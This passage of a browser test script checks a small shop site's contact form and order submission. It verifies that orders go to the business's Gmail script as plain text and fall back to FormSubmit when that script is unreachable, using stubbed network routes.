  await field(page, 'Message').fill('Buy now');
  await page.waitForTimeout(1600);
  await page.getByRole('button', { name: 'Send message' }).click();
  await page.getByRole('heading', { name: 'Message sent' }).waitFor();
  expect(calls === 0, `${calls} emails sent`);
  await context.close();
});
site.server.close();

// ---------------------------------------------------------------- sent from the business's own Gmail
console.log('\nBuilding the site with the Gmail script switched on…');
const SCRIPT = 'https://script.google.com/macros/s/TEST/exec';
build({ VITE_API_BASE: '', VITE_GMAIL_SCRIPT: SCRIPT });
site = await serveDist();

async function orderWith(handler) {
  const { page, context } = await open(site.url, '/products/mango-pickle/');
  const seen = { gmail: [], relay: 0 };
  await page.route('https://script.google.com/**', async (route) => {
    seen.gmail.push({ type: route.request().headers()['content-type'], body: JSON.parse(route.request().postData() || '{}') });
    return handler(route);
  });
  await page.route('https://formsubmit.co/**', async (route) => {
    seen.relay += 1;
    await route.fulfill({ status: 200, contentType: 'application/json', headers: { 'Access-Control-Allow-Origin': '*' }, body: '{"success":"true"}' });
  });
  await page.getByRole('button', { name: 'Buy now' }).click();
  await page.getByRole('heading', { name: 'Your cart' }).waitFor();
  await field(page, 'Your name').fill('Maya');
  await field(page, 'Phone').fill('9844444444');
  await field(page, 'Email').fill('maya@example.com');
  await field(page, 'Street, tole or landmark').fill('Tole 5');
  await field(page, 'Town and district').fill('Hetauda, Makwanpur');
  await page.waitForTimeout(1600);
  await page.getByRole('button', { name: 'Place order' }).click();
  await page.getByRole('heading', { name: /your order is in/ }).waitFor({ timeout: 30000 });
  return { page, context, seen };
}

await check('Gmail script: an order is posted as plain text with the order and readable lines', async () => {
  const { context, seen } = await orderWith((route) =>
    route.fulfill({ status: 200, contentType: 'application/json', headers: { 'Access-Control-Allow-Origin': '*' }, body: '{"ok":true,"reference":"AF-261206-0001"}' }),
  );
  expect(seen.gmail.length === 1 && seen.relay === 0, `gmail ${seen.gmail.length}, relay ${seen.relay}`);
  const g = seen.gmail[0];
  expect(g.type.startsWith('text/plain'), `content type ${g.type}`);
  expect(g.body.type === 'order' && g.body.order.lines[0].slug === 'mango-pickle' && g.body.lines.some(([k]) => k === 'Order') && g.body.email === 'maya@example.com', `body ${JSON.stringify(g.body)}`);
  await context.close();
});

await check('Gmail script cannot be reached: the order goes by FormSubmit instead', async () => {
  const { context, seen } = await orderWith((route) => route.abort());
  expect(seen.gmail.length === 1 && seen.relay === 1, `gmail ${seen.gmail.length}, relay ${seen.relay}`);
  await context.close();
});
site.server.close();
await browser.close();

fs.mkdirSync(path.join(root, 'tests/output'), { recursive: true });
fs.writeFileSync(path.join(root, 'tests/output/last-results.json'), JSON.stringify({ ranAt: new Date().toISOString(), results }, null, 2));
console.log(`\n${results.length - failed} of ${results.length} checks passed`);
process.exit(failed ? 1 : 0);
